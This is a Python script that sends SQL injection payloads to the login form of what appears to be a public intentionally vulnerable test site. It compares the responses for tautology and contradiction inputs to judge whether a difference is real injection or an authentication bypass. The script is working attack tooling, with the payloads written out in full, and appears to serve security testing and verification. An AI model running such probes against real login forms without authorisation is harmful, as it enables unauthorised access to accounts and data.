#!/usr/bin/env python3
"""Explain WHY login.aspx returns different bodies for true/false payloads.

A size difference alone is not SQL injection: it can be reflection of the
payload, a generic "dangerous input" rejection, or a different error page.
This dumps the decisive excerpts so the cause is visible.

Controls used:
  plain        - ordinary address
  true         : -1' OR 3*2*1=6 AND 000725=000725 --   (tautology)
  false        : -1' OR 3*2*0=6 AND 000725=000725 --   (contradiction)
  quote_only   : -1'                                    (syntax break, no logic)
  nologic      : -1' OR 1 --
"""
import hashlib
import re

import requests
from requests.packages.urllib3.exceptions import InsecureRequestWarning

requests.packages.urllib3.disable_warnings(InsecureRequestWarning)

LOGIN = "http://testaspnet.vulnweb.com/login.aspx"
MARKERS = [
    ("login_failed", r"login\s*failed|invalid\s*(user|login|password)|not\s*valid"),
    ("welcome", r"welcome|logout|sign\s*out|my account"),
    ("sql_error", r"unclosed quotation|incorrect syntax|SqlException|System\.Data|"
                  r"OLE DB|ODBC|syntax error|conversion failed"),
    ("validator", r"HttpRequestValidationException|potentially dangerous"),
    ("error_page", r"Server Error in|Runtime Error|Description:|Exception Details"),
]

CASES = [
    ("plain", "notauser@example.com"),
    ("true", "-1' OR 3*2*1=6 AND 000725=000725 -- "),
    ("false", "-1' OR 3*2*0=6 AND 000725=000725 -- "),
    ("quote_only", "-1'"),
    ("nologic", "-1' OR 1 --"),
]


def hidden_fields(html):
    fields, buttons = {}, []
    for match in re.finditer(r"<input\b[^>]*>", html, re.I):
        tag = match.group(0)
        name = re.search(r'name="([^"]*)"', tag, re.I)
        if not name:
            continue
        value = re.search(r'value="([^"]*)"', tag, re.I)
        kind = re.search(r'type="([^"]*)"', tag, re.I)
        kind = (kind.group(1) if kind else "text").lower()
        if kind == "hidden":
            fields[name.group(1)] = value.group(1) if value else ""
        elif kind == "submit":
            buttons.append((name.group(1), value.group(1) if value else "Login"))
    return fields, buttons


def main():
    s = requests.Session()
    s.headers["User-Agent"] = "Mozilla/5.0 (compatible; sqli-retest/1.0)"
    page = s.get(LOGIN, timeout=30)
    fields, buttons = hidden_fields(page.text)
    print("[*] form fields:", ", ".join(sorted(fields)))
    print("[*] buttons    :", buttons)

    bodies = {}
    for label, payload in CASES:
        data = dict(fields)
        data["tbUsername"] = payload
        data["tbPassword"] = "wrongpassword"
        for name, value in buttons:
            data[name] = value
        resp = s.post(LOGIN, data=data, timeout=30, allow_redirects=True)
        body = resp.text
        bodies[label] = body
        print("\n=== %s ===" % label)
        print("  http=%s bytes=%d sha=%s" % (resp.status_code, len(body),
                                             hashlib.sha256(resp.content).hexdigest()[:12]))
        for name, pattern in MARKERS:
            hits = re.findall(pattern, body, re.I)
            if hits:
                print("  marker %-12s x%d %r" % (name, len(hits), str(hits[0])[:60]))
        # does the payload itself come back?
        reflected = payload.strip() in body
        print("  payload reflected: %s" % reflected)
        # a short excerpt of the visible text
        text = re.sub(r"<[^>]+>", " ", body)
        text = re.sub(r"\s+", " ", text).strip()
        print("  text[:220]: %s" % text[:220])

    print("\n=== COMPARISON ===")
    print("true == plain?  %s" % (bodies["true"] == bodies["plain"]))
    print("true == false?  %s" % (bodies["true"] == bodies["false"]))
    print("quote_only == false? %s" % (bodies["quote_only"] == bodies["false"]))
    print("true size %d | false size %d | quote_only %d | nologic %d" % (
        len(bodies["true"]), len(bodies["false"]),
        len(bodies["quote_only"]), len(bodies["nologic"])))

    sql_signal = any(re.search(p, bodies["true"], re.I) for _n, p in MARKERS if _n == "sql_error")
    auth_signal = any(re.search(p, bodies["true"], re.I) for _n, p in MARKERS if _n == "welcome")
    if auth_signal and not sql_signal:
        print("\nVERDICT: the true payload appears to authenticate without valid credentials")
    elif sql_signal:
        print("\nVERDICT: the response contains a database error message -> injection signal,")
        print("         but confirm that true/false still differ once the payload is not reflected")
    else:
        print("\nVERDICT: difference has no SQL or auth marker; inspect the excerpts above")


if __name__ == "__main__":
    main()
